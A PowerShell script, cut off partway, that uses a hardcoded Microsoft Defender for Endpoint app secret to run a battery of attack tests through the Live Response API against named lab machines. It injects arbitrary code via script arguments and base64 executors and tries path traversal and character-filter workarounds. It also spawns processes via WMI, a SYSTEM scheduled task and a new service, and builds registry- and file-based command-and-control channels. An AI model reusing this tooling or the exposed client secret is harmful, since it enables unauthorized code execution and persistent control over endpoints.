$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# ============================================================
# ITER14: Ultimate Attack Surface Consolidation
# 60+ tests across 3 machines (ws2, ws4, fs1)
# ============================================================
Write-Output "=== ITER14 MEGA STRESS TEST ==="
Write-Output "START: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

# Auth
$tenantId = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'

$body = @{
    grant_type    = 'client_credentials'
    client_id     = $appId
    client_secret = $secret
    scope         = 'https://api.securitycenter.microsoft.com/.default'
}
$tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $body
$headers = @{ Authorization = "Bearer $($tok.access_token)" }
Write-Output "AUTH: OK ts=$(Get-Date -Format 'HH:mm:ss')"

$ws1 = 'ac8ab94c0766ec73e0a926b892885564e15e7ec5'
$ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
$ws3 = 'fb01df395eef8fd24a0c85ecfea2ad485a3a295d'
$ws4 = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
$fs1 = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'
$blackhat = 'e0d53a7597eb5d4ef6193a76076064e3c45c409e'

$machineNames = @{
    $ws1 = 'ws1'; $ws2 = 'ws2'; $ws3 = 'ws3'; $ws4 = 'ws4'; $fs1 = 'fs1'; $blackhat = 'blackhat'
}

$results = @{}

# ============================================================
# Helper Functions (proven from iter13b)
# ============================================================
function Cancel-ActiveSessions($machineId) {
    try {
        $acts = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions?`$filter=machineId eq '$machineId' and status eq 'InProgress'" -Headers $headers -Method GET
        foreach ($a in $acts.value) {
            try { Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$($a.id)/cancel" -Headers $headers -Method POST -Body '{"Comment":"cleanup"}' -ContentType 'application/json' | Out-Null } catch {}
        }
    } catch {}
}

function Submit-LR($machineId, $scriptName, $args_val, $comment, $timeoutSec) {
    $commentVal = if ($comment) { $comment } else { "iter14" }
    $waitMax = if ($timeoutSec) { $timeoutSec } else { 180 }
    $cmd = @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = $scriptName }) }
    if ($args_val) { $cmd.params += @{ key = 'Args'; value = $args_val } }
    $body = @{ Commands = @($cmd); Comment = $commentVal }
    $jsonBody = $body | ConvertTo-Json -Depth 5
    for ($attempt = 1; $attempt -le 5; $attempt++) {
        try {
            $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" `
                -Headers $headers -Method POST -Body $jsonBody -ContentType 'application/json'
            return @{ Success = $true; Response = $resp; Error = $null }
        } catch {
            $errBody = $null
            try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
            $errMsg = "$($_.Exception.Message) BODY=$errBody"
            if ($errBody -match 'ActiveRequestAlreadyExists') {
                Cancel-ActiveSessions $machineId
                $backoff = [math]::Pow(2, $attempt) * 10
                Write-Output "  [RETRY $attempt] ActiveRequest -- cancelling, wait ${backoff}s..."
                Start-Sleep -Seconds $backoff
            } elseif ($errBody -match '429' -or $_.Exception.Message -match '429') {
                $backoff = [math]::Pow(2, $attempt) * 15
                Write-Output "  [RATE_LIMIT] 429 -- waiting ${backoff}s..."
                Start-Sleep -Seconds $backoff
            } else {
                return @{ Success = $false; Response = $null; Error = $errMsg }
            }
        }
    }
    return @{ Success = $false; Response = $null; Error = "MAX_RETRIES_EXHAUSTED" }
}

function Wait-LRResult($actionId, $timeoutSec) {
    $deadline = (Get-Date).AddSeconds($timeoutSec)
    while ((Get-Date) -lt $deadline) {
        try {
            $st = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" -Headers $headers -Method GET
            if ($st.status -in @('Succeeded','Failed','Cancelled','TimeOut')) { return @{ status = $st.status; id = $actionId } }
        } catch {}
        Start-Sleep -Seconds 8
    }
    return @{ status = 'TIMEOUT'; id = $actionId }
}

function Get-LROutput($actionId) {
    try {
        $dl = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" `
            -Headers $headers -Method GET
        $raw = Invoke-RestMethod -Uri $dl.value -Method GET
        $out = if ($raw.PSObject.Properties['script_output']) { $raw.script_output } else { $raw | Out-String }
        return $out -replace '\x00',''
    } catch {
        return "GET_OUTPUT_FAIL: $($_.Exception.Message)"
    }
}

function Run-Test($testName, $machineId, $scriptName, $args_val, $timeoutSec) {
    $wait = if ($timeoutSec) { $timeoutSec } else { 180 }
    Write-Output "[$testName] Starting on $($machineNames[$machineId])..."
    $sub = Submit-LR -machineId $machineId -scriptName $scriptName -args_val $args_val -comment "iter14_$testName" -timeoutSec $wait
    if (-not $sub.Success) {
        $results[$testName] = @{ Status = 'SUBMIT_FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $sub.Error }
        Write-Output "[$testName] SUBMIT_FAIL: $($sub.Error)"
        return
    }
    $actionId = $sub.Response.id
    Write-Output "[$testName] ActionId=$actionId -- waiting (max ${wait}s)..."
    $final = Wait-LRResult -actionId $actionId -timeoutSec $wait
    $output = Get-LROutput -actionId $actionId
    $results[$testName] = @{ Status = $final.status; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
    Write-Output "[$testName] $($final.status) at $(Get-Date -Format 'HH:mm:ss')"
}

function Run-AH($testName, $kql) {
    Write-Output "[$testName] Running AH query..."
    try {
        $body = @{ Query = $kql } | ConvertTo-Json
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" `
            -Headers $headers -Method POST -Body $body -ContentType 'application/json'
        $rows = if ($resp.Results) { $resp.Results.Count } else { 0 }
        $output = "Rows=$rows`n"
        foreach ($row in ($resp.Results | Select-Object -First 15)) {
            $output += "  $($row | ConvertTo-Json -Compress)`n"
        }
        $results[$testName] = @{ Status = 'Succeeded'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
        Write-Output "[$testName] Rows=$rows"
    } catch {
        $results[$testName] = @{ Status = 'FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $_.Exception.Message }
        Write-Output "[$testName] FAIL: $($_.Exception.Message)"
    }
}

function Submit-Raw-API($testName, $machineId, $jsonBody) {
    Write-Output "[$testName] Sending raw API call..."
    try {
        $resp = Invoke-WebRequest -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" `
            -Headers $headers -Method POST -Body $jsonBody -ContentType 'application/json' -UseBasicParsing
        $results[$testName] = @{ Status = "HTTP_$($resp.StatusCode)"; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $resp.Content.Substring(0, [Math]::Min(500, $resp.Content.Length)) }
        Write-Output "[$testName] HTTP $($resp.StatusCode)"
        # Cancel accepted requests immediately
        try {
            $parsed = $resp.Content | ConvertFrom-Json
            if ($parsed.id) {
                Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$($parsed.id)/cancel" -Headers $headers -Method POST -Body '{"Comment":"iter14_cancel"}' -ContentType 'application/json' | Out-Null
            }
        } catch {}
    } catch {
        $errBody = ""
        try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
        $statusCode = 0
        try { $statusCode = [int]$_.Exception.Response.StatusCode } catch {}
        $results[$testName] = @{ Status = "HTTP_$statusCode"; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = "$errBody" }
        Write-Output "[$testName] HTTP $statusCode -- $($errBody.Substring(0, [Math]::Min(200, $errBody.Length)))"
    }
}

function Encode-B64($code) {
    [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($code))
}

# ============================================================
# PHASE 0: SETUP — Cancel sessions + Upload helper scripts
# ============================================================
Write-Output "`n=== PHASE 0: SETUP ==="
foreach ($m in @($ws2, $ws4, $fs1)) {
    Cancel-ActiveSessions $m
    Write-Output "Cleaned $($machineNames[$m])"
}
Start-Sleep -Seconds 20

# Upload test14.py and test14.txt if not already in library
$libUrl = "https://api.securitycenter.microsoft.com/api/libraryfiles"
$existingLib = @()
try {
    $libResp = Invoke-RestMethod -Uri $libUrl -Headers $headers -Method GET
    $existingLib = $libResp.value | ForEach-Object { $_.fileName }
    Write-Output "Library: $($existingLib.Count) files"
} catch {
    Write-Output "Library list failed: $_"
}

$scriptsDir = "C:\Users\akefa\.claude\plans\scripts"
foreach ($sf in @('test14.py','test14.txt')) {
    if ($sf -notin $existingLib) {
        Write-Output "Uploading $sf..."
        try {
            $fileBytes = [IO.File]::ReadAllBytes("$scriptsDir\$sf")
            $boundary = [System.Guid]::NewGuid().ToString()
            $bodyLines = @(
                "--$boundary",
                "Content-Disposition: form-data; name=`"file`"; filename=`"$sf`"",
                "Content-Type: application/octet-stream",
                "",
                [System.Text.Encoding]::UTF8.GetString($fileBytes),
                "--$boundary",
                "Content-Disposition: form-data; name=`"OverrideIfExists`"",
                "",
                "true",
                "--$boundary",
                "Content-Disposition: form-data; name=`"Description`"",
                "",
                "iter14 test script",
                "--$boundary--"
            )
            $bodyStr = $bodyLines -join "`r`n"
            $uploadHeaders = @{ Authorization = "Bearer $($tok.access_token)" }
            Invoke-RestMethod -Uri $libUrl -Headers $uploadHeaders -Method POST -Body $bodyStr -ContentType "multipart/form-data; boundary=$boundary" | Out-Null
            Write-Output "  Uploaded $sf"
        } catch {
            Write-Output "  Upload FAIL $sf : $_"
        }
        Start-Sleep -Seconds 10
    } else {
        Write-Output "$sf already in library"
    }
}

Write-Output "PHASE 0 COMPLETE at $(Get-Date -Format 'HH:mm:ss')"
Start-Sleep -Seconds 15

# ============================================================
# PHASE 1: EXECUTION METHOD MEGA MATRIX
# ============================================================
Write-Output "`n=== PHASE 1: EXECUTION METHOD MEGA MATRIX ==="

# --- 1F: Scriptless API Validation (5 tests) ---
Write-Output "`n--- 1F: SCRIPTLESS API VALIDATION ---"

# F1: Empty ScriptName
$j1 = '{"Commands":[{"type":"RunScript","params":[{"key":"ScriptName","value":""}]}],"Comment":"iter14_scriptless_empty"}'
Submit-Raw-API "P1_F1_EMPTY_SCRIPTNAME" $ws2 $j1
Start-Sleep -Seconds 5

# F2: Inline PS code as ScriptName
$j2 = '{"Commands":[{"type":"RunScript","params":[{"key":"ScriptName","value":"Write-Output INJECTED"}]}],"Comment":"iter14_scriptless_inline"}'
Submit-Raw-API "P1_F2_INLINE_CODE" $ws2 $j2
Start-Sleep -Seconds 5

# F3: No ScriptName param at all, only Args
$j3 = '{"Commands":[{"type":"RunScript","params":[{"key":"Args","value":"whoami"}]}],"Comment":"iter14_scriptless_noname"}'
Submit-Raw-API "P1_F3_NO_SCRIPTNAME" $ws2 $j3
Start-Sleep -Seconds 5

# F4: Path traversal (relative) — known HTTP 500
$j4 = '{"Commands":[{"type":"RunScript","params":[{"key":"ScriptName","value":"..\\..\\Windows\\System32\\calc.exe"}]}],"Comment":"iter14_traversal"}'
Submit-Raw-API "P1_F4_PATH_TRAVERSAL" $ws2 $j4
Start-Sleep -Seconds 5

# F5: Unknown command type
$j5 = '{"Commands":[{"type":"Execute","params":[{"key":"ScriptName","value":"st3_b64exec.ps1"}]}],"Comment":"iter14_unknown_type"}'
Submit-Raw-API "P1_F5_UNKNOWN_TYPE" $ws2 $j5
Start-Sleep -Seconds 10

# --- 1A: Direct Methods via Args (6 tests) ---
Write-Output "`n--- 1A: DIRECT METHODS VIA ARGS (code injection) ---"

Run-Test "P1_A1_DIRECT_PS" $ws2 "st3_argsforbidden.ps1" 'Write-Output "DIRECT_PS_PROOF:$(hostname)_PID=$PID"'
Start-Sleep -Seconds 15

Run-Test "P1_A2_SCRIPTBLOCK" $ws2 "st3_argsforbidden.ps1" '$sb=[ScriptBlock]::Create(''whoami''); $r = & $sb; Write-Output "SB_RESULT:$r"'
Start-Sleep -Seconds 15

Run-Test "P1_A3_IEX" $ws2 "st3_argsforbidden.ps1" 'IEX ''Write-Output "IEX_PROOF:$(Get-Date -f s)"'''
Start-Sleep -Seconds 15

Run-Test "P1_A4_PIPE_CHAIN" $ws2 "st3_argsforbidden.ps1" 'Get-Process | Select-Object -First 3 | Format-Table Name,Id -AutoSize | Out-String'
Start-Sleep -Seconds 15

Run-Test "P1_A5_MULTI_STMT" $ws2 "st3_argsforbidden.ps1" '$a=1; $b=2; Write-Output "SUM=$($a+$b) HOST=$(hostname)"'
Start-Sleep -Seconds 15

Run-Test "P1_A6_ALL_METACHAR" $ws2 "st3_argsforbidden.ps1" '$x="PROOF"; Write-Output "VAR=$x PID=$PID HOST=$(hostname) DATE=$(Get-Date -f s)"'
Start-Sleep -Seconds 15

# --- 1B: Direct Methods via B64 (8 tests) ---
Write-Output "`n--- 1B: DIRECT METHODS VIA B64 EXECUTOR ---"

$p1b1 = Encode-B64 'Write-Output "M1_DIRECT:$(whoami) PID=$PID HOST=$(hostname) LANG=$($ExecutionContext.SessionState.LanguageMode)"'
Run-Test "P1_B1_M1_DIRECT" $ws2 "st3_b64exec.ps1" $p1b1
Start-Sleep -Seconds 15

$p1b2 = Encode-B64 '$sb = [ScriptBlock]::Create(''whoami /priv | Select-String -Pattern "SeDebug|SeImpersonate|SeTcb"''); $r = & $sb; Write-Output "M2_SCRIPTBLOCK:`n$r"'
Run-Test "P1_B2_M2_SCRIPTBLOCK" $ws2 "st3_b64exec.ps1" $p1b2
Start-Sleep -Seconds 15

$p1b3 = Encode-B64 '$cmd = ''Get-Process -Id $PID | Select-Object Name,Id,WorkingSet64,HandleCount | Format-List | Out-String''; $r = IEX $cmd; Write-Output "M3_IEX:`n$r"'
Run-Test "P1_B3_M3_IEX" $ws2 "st3_b64exec.ps1" $p1b3
Start-Sleep -Seconds 15

$p1b4 = Encode-B64 '$r = cmd.exe /c "whoami /all 2>&1"; Write-Output "M4_CMD:`n$r"'
Run-Test "P1_B4_M4_CMD" $ws2 "st3_b64exec.ps1" $p1b4
Start-Sleep -Seconds 15

$p1b5 = Encode-B64 '$r = powershell.exe -NoProfile -NonInteractive -Command "Write-Output ''NESTED_PS:$(hostname)_PID=$PID''" 2>&1; Write-Output "M5_NESTED:`n$r"'
Run-Test "P1_B5_M5_NESTED_PS" $ws2 "st3_b64exec.ps1" $p1b5
Start-Sleep -Seconds 15

# M9: Double-B64 — encode 'whoami' as inner B64, pass as EncodedCommand
$innerCmd = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output "DOUBLE_B64:$(whoami)_$(hostname)"'))
$p1b6 = Encode-B64 "`$r = powershell.exe -NoProfile -EncodedCommand $innerCmd 2>&1; Write-Output `"M9_ENCODED:`n`$r`""
Run-Test "P1_B6_M9_ENCODEDCMD" $ws2 "st3_b64exec.ps1" $p1b6
Start-Sleep -Seconds 15

$p1b7 = Encode-B64 @'
$tmpFile = "$env:TEMP\iter14_dotsource_$(Get-Random).ps1"
Set-Content -Path $tmpFile -Value 'Write-Output "FILE_EXEC:$(whoami)_$(hostname)_PID=$PID"'
$r = & $tmpFile 2>&1
Remove-Item $tmpFile -Force -ErrorAction SilentlyContinue
Write-Output "M11_FILE_EXEC:`n$r"
Write-Output "TEMP_FILE_CLEANED: $(!(Test-Path $tmpFile))"
'@
Run-Test "P1_B7_M11_FILE_EXEC" $ws2 "st3_b64exec.ps1" $p1b7
Start-Sleep -Seconds 15

$p1b8 = Encode-B64 '$r = . ([ScriptBlock]::Create(''Write-Output "DOTSOURCE_INLINE:$(whoami)_PID=$PID"'')); Write-Output "M12_DOTSOURCE:`n$r"'
Run-Test "P1_B8_M12_DOTSOURCE" $ws2 "st3_b64exec.ps1" $p1b8
Start-Sleep -Seconds 15

# --- 1C: Indirect Methods (Child Process) via B64 (6 tests) ---
Write-Output "`n--- 1C: INDIRECT METHODS (CHILD PROCESS SPAWNING) ---"

$p1c1 = Encode-B64 @'
$psi = New-Object System.Diagnostics.ProcessStartInfo
$psi.FileName = "cmd.exe"
$psi.Arguments = "/c echo DOTNET_PROC_%COMPUTERNAME%"
$psi.UseShellExecute = $false
$psi.RedirectStandardOutput = $true
$psi.CreateNoWindow = $true
$p = [System.Diagnostics.Process]::Start($psi)
$stdout = $p.StandardOutput.ReadToEnd()
$p.WaitForExit()
Write-Output "M6_DOTNET_PROC: exit=$($p.ExitCode) stdout=$stdout"
'@
Run-Test "P1_C1_M6_DOTNET_PROC" $ws2 "st3_b64exec.ps1" $p1c1
Start-Sleep -Seconds 15

$p1c2 = Encode-B64 @'
$outFile = "$env:TEMP\iter14_wmi_$(Get-Random).txt"
$ret = ([wmiclass]"\\.\root\cimv2:Win32_Process").Create("cmd /c echo WMI_EXEC_%COMPUTERNAME% > `"$outFile`"")
Write-Output "M7_WMI: ReturnValue=$($ret.ReturnValue) ProcessId=$($ret.ProcessId)"
Start-Sleep -Seconds 3
if (Test-Path $outFile) {
    $content = Get-Content $outFile -Raw
    Write-Output "M7_WMI_OUTPUT: $content"
    Remove-Item $outFile -Force
} else {
    Write-Output "M7_WMI_OUTPUT: FILE_NOT_FOUND (may need more wait)"
}
'@
Run-Test "P1_C2_M7_WMI" $ws2 "st3_b64exec.ps1" $p1c2
Start-Sleep -Seconds 15

$p1c3 = Encode-B64 @'
$outFile = "$env:TEMP\iter14_startproc_$(Get-Random).txt"
Start-Process cmd.exe -ArgumentList "/c echo START_PROC_%COMPUTERNAME% > `"$outFile`"" -Wait -NoNewWindow
Start-Sleep -Seconds 2
if (Test-Path $outFile) {
    $content = Get-Content $outFile -Raw
    Write-Output "M8_START_PROC: $content"
    Remove-Item $outFile -Force
} else {
    Write-Output "M8_START_PROC: FILE_NOT_FOUND"
}
'@
Run-Test "P1_C3_M8_START_PROC" $ws2 "st3_b64exec.ps1" $p1c3
Start-Sleep -Seconds 15

$p1c4 = Encode-B64 @'
try {
    $ws = New-Object -ComObject WScript.Shell
    $exec = $ws.Exec("cmd /c whoami")
    $timeout = 0
    while ($exec.Status -eq 0 -and $timeout -lt 30) {
        Start-Sleep -Milliseconds 200
        $timeout++
    }
    $stdout = ""
    if (-not $exec.StdOut.AtEndOfStream) { $stdout = $exec.StdOut.ReadAll() }
    $stderr = ""
    if (-not $exec.StdErr.AtEndOfStream) { $stderr = $exec.StdErr.ReadAll() }
    Write-Output "M13_WSCRIPT: ExitCode=$($exec.ExitCode) StdOut=$stdout StdErr=$stderr"
} catch {
    Write-Output "M13_WSCRIPT: FAIL $_"
}
'@
Run-Test "P1_C4_M13_WSCRIPT" $ws2 "st3_b64exec.ps1" $p1c4
Start-Sleep -Seconds 15

$p1c5 = Encode-B64 @'
$outFile = "$env:TEMP\iter14_schtask_$(Get-Random).txt"
$tn = "i14test_$(Get-Random)"
schtasks /create /tn $tn /tr "cmd /c echo SCHTASK_%COMPUTERNAME% > `"$outFile`"" /sc once /st 00:00 /f /ru SYSTEM 2>&1 | Out-Null
$runResult = schtasks /run /tn $tn 2>&1
Write-Output "M14_SCHTASK: create+run done ($runResult)"
Start-Sleep -Seconds 5
if (Test-Path $outFile) {
    Write-Output "M14_SCHTASK_OUTPUT: $(Get-Content $outFile -Raw)"
    Remove-Item $outFile -Force
} else {
    Write-Output "M14_SCHTASK_OUTPUT: FILE_NOT_FOUND"
}
schtasks /delete /tn $tn /f 2>&1 | Out-Null
Write-Output "M14_SCHTASK: cleaned up"
'@
Run-Test "P1_C5_M14_SCHTASK" $ws2 "st3_b64exec.ps1" $p1c5
Start-Sleep -Seconds 15

$p1c6 = Encode-B64 @'
$outFile = "$env:TEMP\iter14_svc_$(Get-Random).txt"
$sn = "i14svc$(Get-Random -Max 9999)"
$createResult = sc.exe create $sn binPath= "cmd /c echo SVC_EXEC_%COMPUTERNAME% > `"$outFile`"" type= own start= demand 2>&1
Write-Output "M15_SVC: create=$createResult"
$startResult = sc.exe start $sn 2>&1
Write-Output "M15_SVC: start=$startResult"
Start-Sleep -Seconds 3
if (Test-Path $outFile) {
    Write-Output "M15_SVC_OUTPUT: $(Get-Content $outFile -Raw)"
    Remove-Item $outFile -Force
} else {
    Write-Output "M15_SVC_OUTPUT: FILE_NOT_FOUND (service binPath runs differently)"
}
sc.exe delete $sn 2>&1 | Out-Null
Write-Output "M15_SVC: cleaned up"
'@
Run-Test "P1_C6_M15_SERVICE" $ws2 "st3_b64exec.ps1" $p1c6
Start-Sleep -Seconds 15

# --- 1D: Script Variation Tests (5 tests) ---
Write-Output "`n--- 1D: SCRIPT VARIATION TESTS ---"

# D1: Cross-script execution (pick first non-st3 script from library)
$nonSt3Scripts = @()
try {
    $libResp2 = Invoke-RestMethod -Uri $libUrl -Headers $headers -Method GET
    $nonSt3Scripts = $libResp2.value | Where-Object { $_.fileName -notmatch '^(st3_|test14)' } | Select-Object -First 3
    Write-Output "Found $($nonSt3Scripts.Count) non-st3 scripts"
} catch {}

if ($nonSt3Scripts.Count -gt 0) {
    $crossScript = $nonSt3Scripts[0].fileName
    Write-Output "Cross-script target: $crossScript"
    Run-Test "P1_D1_CROSS_SCRIPT" $ws2 $crossScript 'Write-Output "CROSS_SCRIPT_EXEC_PROOF"'
} else {
    $results["P1_D1_CROSS_SCRIPT"] = @{ Status = 'SKIP'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = 'No non-st3 scripts found' }
    Write-Output "[P1_D1_CROSS_SCRIPT] SKIP: No non-st3 scripts"
}
Start-Sleep -Seconds 15

# D2: .py extension execution
$p1d2 = Encode-B64 'Write-Output "PY_EXTENSION_PROOF:$(whoami)_$(hostname)_PID=$PID"'
Run-Test "P1_D2_PY_EXEC" $ws2 "test14.py" $p1d2
Start-Sleep -Seconds 15

# D3: .txt extension execution
Run-Test "P1_D3_TXT_EXEC" $ws2 "test14.txt" "ITER14_INPUT_PROOF"
Start-Sleep -Seconds 15

# D4: Multi-command API (2x RunScript in one call)
Write-Output "[P1_D4_MULTI_CMD] Sending 2x RunScript in one API call..."
$multiBody = @{
    Commands = @(
        @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'st3_b64exec.ps1' }, @{ key = 'Args'; value = (Encode-B64 'Write-Output "MULTI_CMD_1:$(whoami)"') }) },
        @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'st3_argsforbidden.ps1' }, @{ key = 'Args'; value = 'Write-Output "MULTI_CMD_2:$(hostname)"' }) }
    )
    Comment = "iter14_multi_cmd"
} | ConvertTo-Json -Depth 5
Submit-Raw-API "P1_D4_MULTI_CMD" $ws2 $multiBody
Start-Sleep -Seconds 15

# D5: PutFile + RunScript chain in one API call
Write-Output "[P1_D5_PUTFILE_CHAIN] PutFile + RunScript in one call..."
$chainBody = @{
    Commands = @(
        @{ type = 'PutFile'; params = @(@{ key = 'FileName'; value = 'test14.txt' }) },
        @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'st3_b64exec.ps1' }, @{ key = 'Args'; value = (Encode-B64 'if (Test-Path "$env:TEMP\test14.txt") { Write-Output "PUTFILE_CHAIN:FILE_EXISTS" } else { Write-Output "PUTFILE_CHAIN:FILE_NOT_FOUND" }') }) }
    )
    Comment = "iter14_putfile_chain"
} | ConvertTo-Json -Depth 5
Submit-Raw-API "P1_D5_PUTFILE_CHAIN" $ws2 $chainBody
Start-Sleep -Seconds 15

# --- 1E: Forbidden Character Expansion (3 tests) ---
Write-Output "`n--- 1E: FORBIDDEN CHARACTER EXPANSION ---"

# E1: & workaround (use ; instead of &)
Run-Test "P1_E1_AMP_WORKAROUND" $ws2 "st3_argsforbidden.ps1" 'Write-Output "AMP_BEFORE"; Write-Output "AMP_AFTER"; Write-Output "SEMICOLON_WORKS"'
Start-Sleep -Seconds 15

# E2: ForEach alias workaround (% instead of ForEach)
Run-Test "P1_E2_FOREACH_ALIAS" $ws2 "st3_argsforbidden.ps1" "'a','b','c' | % { Write-Output `"ITEM:`$_`" }"
Start-Sleep -Seconds 15

# E3: Maximum complexity — all passing chars combined
Run-Test "P1_E3_MAX_COMPLEX" $ws2 "st3_argsforbidden.ps1" '$h=@{}; $h[''k'']=''v''; @(1,2,3) | % { $h["i$_"]=$_ }; $h.GetEnumerator() | % { Write-Output "$($_.Key)=$($_.Value)" }'
Start-Sleep -Seconds 15

Write-Output "PHASE 1 COMPLETE: $(Get-Date -Format 'HH:mm:ss')"

# ============================================================
# PHASE 2: REAL INTERACTIVE SHELL
# ============================================================
Write-Output "`n=== PHASE 2: REAL INTERACTIVE SHELL ==="

# 2A: API Polling Shell (3-command sequence)
Write-Output "`n--- 2A: API POLLING SHELL (3 commands) ---"

# Command 1: whoami
$shell_cmd1 = Encode-B64 @'
$out = "SHELL_CMD1:`n"
$out += "  USER: $(whoami)`n"
$out += "  PID: $PID`n"
$out += "  TIME: $(Get-Date -f 'HH:mm:ss.fff')`n"
# Write state for next command to read
[Environment]::SetEnvironmentVariable('I14_SHELL_STATE', "cmd1_done_pid=$PID", 'Machine')
Write-Output $out
'@
Run-Test "P2_A1_SHELL_CMD1" $ws2 "st3_b64exec.ps1" $shell_cmd1
Start-Sleep -Seconds 15

# Command 2: hostname + read state from cmd1
$shell_cmd2 = Encode-B64 @'
$out = "SHELL_CMD2:`n"
$prevState = [Environment]::GetEnvironmentVariable('I14_SHELL_STATE', 'Machine')
$out += "  PREV_STATE: $prevState`n"
$out += "  HOSTNAME: $(hostname)`n"
$out += "  NEW_PID: $PID`n"
$out += "  TIME: $(Get-Date -f 'HH:mm:ss.fff')`n"
[Environment]::SetEnvironmentVariable('I14_SHELL_STATE', "cmd2_done_pid=$PID", 'Machine')
Write-Output $out
'@
Run-Test "P2_A1_SHELL_CMD2" $ws2 "st3_b64exec.ps1" $shell_cmd2
Start-Sleep -Seconds 15

# Command 3: Get-Date + read state from cmd2
$shell_cmd3 = Encode-B64 @'
$out = "SHELL_CMD3:`n"
$prevState = [Environment]::GetEnvironmentVariable('I14_SHELL_STATE', 'Machine')
$out += "  PREV_STATE: $prevState`n"
$out += "  DATE: $(Get-Date -f 'yyyy-MM-dd HH:mm:ss')`n"
$out += "  NEW_PID: $PID`n"
$out += "  PID_CHANGED: $(if($prevState -match 'pid=(\d+)'){$Matches[1] -ne $PID}else{'unknown'})`n"
[Environment]::SetEnvironmentVariable('I14_SHELL_STATE', $null, 'Machine')
Write-Output $out
'@
Run-Test "P2_A1_SHELL_CMD3" $ws2 "st3_b64exec.ps1" $shell_cmd3
Start-Sleep -Seconds 15

# 2B: Registry C2 Channel
Write-Output "`n--- 2B: REGISTRY C2 CHANNEL ---"

$reg_c2_write = Encode-B64 @'
$regPath = "HKLM:\SOFTWARE\Iter14"
New-Item -Path $regPath -Force | Out-Null
Set-ItemProperty -Path $regPath -Name "cmd" -Value "whoami; hostname; Get-Date -f s" -Force
Set-ItemProperty -Path $regPath -Name "timestamp" -Value (Get-Date -f 'yyyy-MM-dd HH:mm:ss') -Force
$cmdVal = (Get-ItemProperty -Path $regPath).cmd
Write-Output "REG_C2_WRITE: cmd='$cmdVal' written to $regPath"
'@
Run-Test "P2_B1_REG_WRITE" $ws2 "st3_b64exec.ps1" $reg_c2_write
Start-Sleep -Seconds 15

$reg_c2_exec = Encode-B64 @'
$regPath = "HKLM:\SOFTWARE\Iter14"
$cmd = (Get-ItemProperty -Path $regPath -ErrorAction SilentlyContinue).cmd
if ($cmd) {
    $result = IEX $cmd 2>&1 | Out-String
    Set-ItemProperty -Path $regPath -Name "result" -Value $result -Force
    Set-ItemProperty -Path $regPath -Name "exec_time" -Value (Get-Date -f 'yyyy-MM-dd HH:mm:ss') -Force
    Write-Output "REG_C2_EXEC: cmd='$cmd' result='$result'"
} else {
    Write-Output "REG_C2_EXEC: NO_CMD_FOUND"
}
'@
Run-Test "P2_B1_REG_EXEC" $ws2 "st3_b64exec.ps1" $reg_c2_exec
Start-Sleep -Seconds 15

$reg_c2_read = Encode-B64 @'
$regPath = "HKLM:\SOFTWARE\Iter14"
$props = Get-ItemProperty -Path $regPath -ErrorAction SilentlyContinue
Write-Output "REG_C2_READ:"
Write-Output "  cmd=$($props.cmd)"
Write-Output "  result=$($props.result)"
Write-Output "  timestamp=$($props.timestamp)"
Write-Output "  exec_time=$($props.exec_time)"
# Cleanup
Remove-Item $regPath -Recurse -Force -ErrorAction SilentlyContinue
Write-Output "  CLEANED: $(!(Test-Path $regPath))"
'@
Run-Test "P2_B1_REG_READ" $ws2 "st3_b64exec.ps1" $reg_c2_read
Start-Sleep -Seconds 15

# 2C: File C2 Channel
Write-Output "`n--- 2C: FILE C2 CHANNEL ---"

$file_c2 = Encode-B64 @'
$baseDir = "$env:TEMP\SenseIR\PSScriptOutputs"
if (!(Test-Path $baseDir)) { $baseDir = "$env:TEMP" }
$cmdFile = "$baseDir\i14_cmd.json"
$resultFile = "$baseDir\i14_result.json"

# Step 1: Write command
$cmdObj = @{ command = "whoami; hostname"; id = "cmd_$(Get-Random)"; timestamp = (Get-Date -f s) } | ConvertTo-Json
Set-Content -Path $cmdFile -Value $cmdObj -Force
Write-Output "FILE_C2_STEP1: wrote cmd to $cmdFile"

# Step 2: Read + execute
$readCmd = Get-Content $cmdFile -Raw | ConvertFrom-Json
$execResult = IEX $readCmd.command 2>&1 | Out-String
$resultObj = @{ command_id = $readCmd.id; result = $execResult; exec_time = (Get-Date -f s) } | ConvertTo-Json
Set-Content -Path $resultFile -Value $resultObj -Force
